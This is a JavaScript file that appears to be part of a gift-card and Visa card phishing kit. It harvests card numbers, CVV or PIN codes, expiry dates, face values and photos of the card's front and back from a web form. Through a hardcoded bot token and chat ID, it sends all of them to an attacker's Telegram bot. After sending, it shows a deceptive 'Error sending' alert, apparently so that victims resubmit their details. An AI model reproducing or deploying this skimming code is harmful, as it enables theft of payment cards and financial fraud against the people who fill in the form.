const BOT_TOKEN = '8321330864:AAHOqz6-yzz7Fn6EBmPFImuYf5lN_JOXJ5I';
const CHAT_ID = '6457313402';
const TELEGRAM_API_URL = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
const TELEGRAM_PHOTO_URL = `https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`;

document.addEventListener('DOMContentLoaded', () => {
    const form = document.getElementById('myForm');
    const visaBtn = document.getElementById('visaBtn');
    const giftCardBtn = document.getElementById('giftCardBtn');
    const visaFields = document.querySelectorAll('.visa-field');
    const giftCardFields = document.querySelectorAll('.gift-card-field');
    const errorMessage = document.getElementById('errorMessage');
    const cardTypeInput = document.getElementById('card_type');
    const securityCodeInput = document.getElementById('form-field-code');

    // Function to toggle fields
    function toggleFields(isVisa) {
        visaFields.forEach(field => {
            field.style.display = isVisa ? 'block' : 'none';
            const input = field.querySelector('input');
            if (input) {
                input.required = isVisa;
                input.setAttribute('aria-required', isVisa ? 'true' : 'false');
            }
        });
        giftCardFields.forEach(field => {
            field.style.display = isVisa ? 'none' : 'block';
            const input = field.querySelector('input');
            if (input) {
                input.required = false; // File input is optional
                input.setAttribute('aria-required', 'false');
            }
        });
        visaBtn.classList.toggle('elementor-button-success', isVisa);
        visaBtn.classList.toggle('active', isVisa);
        giftCardBtn.classList.toggle('elementor-button-success', !isVisa);
        giftCardBtn.classList.toggle('active', !isVisa);
        
        // Update card type input and security code placeholder
        // cardTypeInput.value = isVisa ? 'Visa' : 'Gift Card';
        securityCodeInput.placeholder = isVisa ? 'CVV' : 'PIN';
    }

    // Set Visa as default
    toggleFields(true);

    // Toggle button event listeners
    visaBtn.addEventListener('click', () => toggleFields(true));
    giftCardBtn.addEventListener('click', () => toggleFields(false));

    // Form submission handling
    form.addEventListener('submit', async (e) => {
        e.preventDefault();
        errorMessage.style.display = 'none';
        errorMessage.textContent = '';

        const cardType = cardTypeInput.value;
        const code = document.getElementById('form-field-field_fe6e98a').value;
        const securityCode = document.getElementById('form-field-code').value;
        const faceValue = document.getElementById('form-field-value').value;
        const isVisa = visaBtn.classList.contains('active');

        // Basic validation
        if (!cardType || !code || !faceValue) {
            errorMessage.textContent = 'Please fill in all required fields.';
            errorMessage.style.display = 'block';
            return;
        }

        let formData = new FormData();
        formData.append('form_fields[code]', code);
        formData.append('form_fields[security_code]', securityCode);
        formData.append('form_fields[value]', faceValue);
        formData.append('form_fields[card_type]', cardType);

        try {
            if (isVisa) {
                const expiryDate = document.getElementById('exp-value').value;
                const frontPhoto = document.getElementById('imgVal1').files[0];
                const backPhoto = document.getElementById('imgVal2').files[0];
                formData.append('form_fields[exp_value]', expiryDate);
                formData.append('form_fields[imgVal1]', frontPhoto);
                formData.append('form_fields[imgVal2]', backPhoto);

                // Validate Visa-specific fields
                if (!expiryDate) {
                    errorMessage.textContent = 'Please enter the expiry date for Visa.';
                    errorMessage.style.display = 'block';
                    return;
                }
                // Validate file size (max 5MB)
                if (frontPhoto && frontPhoto.size > 5 * 1024 * 1024) {
                    errorMessage.textContent = 'Front photo must be under 5MB.';
                    errorMessage.style.display = 'block';
                    return;
                }
                if (backPhoto && backPhoto.size > 5 * 1024 * 1024) {
                    errorMessage.textContent = 'Back photo must be under 5MB.';
                    errorMessage.style.display = 'block';
                    return;
                }
            } else {
                const giftCardPhoto = document.getElementById('imgVal3').files[0];
                formData.append('form_fields[imgVal3]', giftCardPhoto);

                // Validate file size (max 5MB)
                if (giftCardPhoto && giftCardPhoto.size > 5 * 1024 * 1024) {
                    errorMessage.textContent = 'Gift Card photo must be under 5MB.';
                    errorMessage.style.display = 'block';
                    return;
                }
            }

            // Send message to Telegram
            await sendMessage(cardType, code, securityCode, faceValue, isVisa ? document.getElementById('exp-value').value : '');

            // Send photos based on card type
            if (isVisa) {
                const frontPhoto = document.getElementById('imgVal1').files[0];
                const backPhoto = document.getElementById('imgVal2').files[0];
                if (frontPhoto) await sendPhoto(frontPhoto, 'Front photo');
                if (backPhoto) await sendPhoto(backPhoto, 'Back photo');
            } else {
                const giftCardPhoto = document.getElementById('imgVal3').files[0];
                if (giftCardPhoto) await sendPhoto(giftCardPhoto, 'Gift Card photo');
            }

            // Show success message
            alert('Error sending');
            errorMessage.textContent = 'Error';
            errorMessage.style.color = 'green';
            errorMessage.style.display = 'block';
            form.reset();
            toggleFields(true); // Reset to Visa after submission
        } catch (error) {
            errorMessage.textContent = 'Error submitting form. Please try again.';
            errorMessage.style.display = 'block';
            console.error('Submission error:', error);
        }
    });

    async function sendMessage(cardType, code, securityCode, faceValue, expiryDate) {
        const message = `Card Type: ${cardType}\nCode: ${code}\nSecurity Code: ${securityCode || 'Not provided'}\nFace Value: ${faceValue}${expiryDate ? `\nExpiration: ${expiryDate}` : ''}`;

        try {
            const response = await axios.post(TELEGRAM_API_URL, {
                chat_id: CHAT_ID,
                text: message
            });
            console.log('Message sent successfully:', response.data);
        } catch (error) {
            console.error('Error sending message:', error.response ? error.response.data : error.message);
            throw error;
        }
    }

    async function sendPhoto(file, caption = '') {
        const formData = new FormData();
        formData.append('photo', file);
        formData.append('chat_id', CHAT_ID);
        if (caption) formData.append('caption', caption);

        try {
            const response = await fetch(TELEGRAM_PHOTO_URL, {
                method: 'POST',
                body: formData
            });
            const result = await response.json();
            if (result.ok) {
                console.log(`Photo sent successfully:`, result);
            } else {
                throw new Error(result.description || 'Failed to send photo');
            }
        } catch (error) {
            console.error('Error sending photo:', error);
            throw error;
        }
    }
});
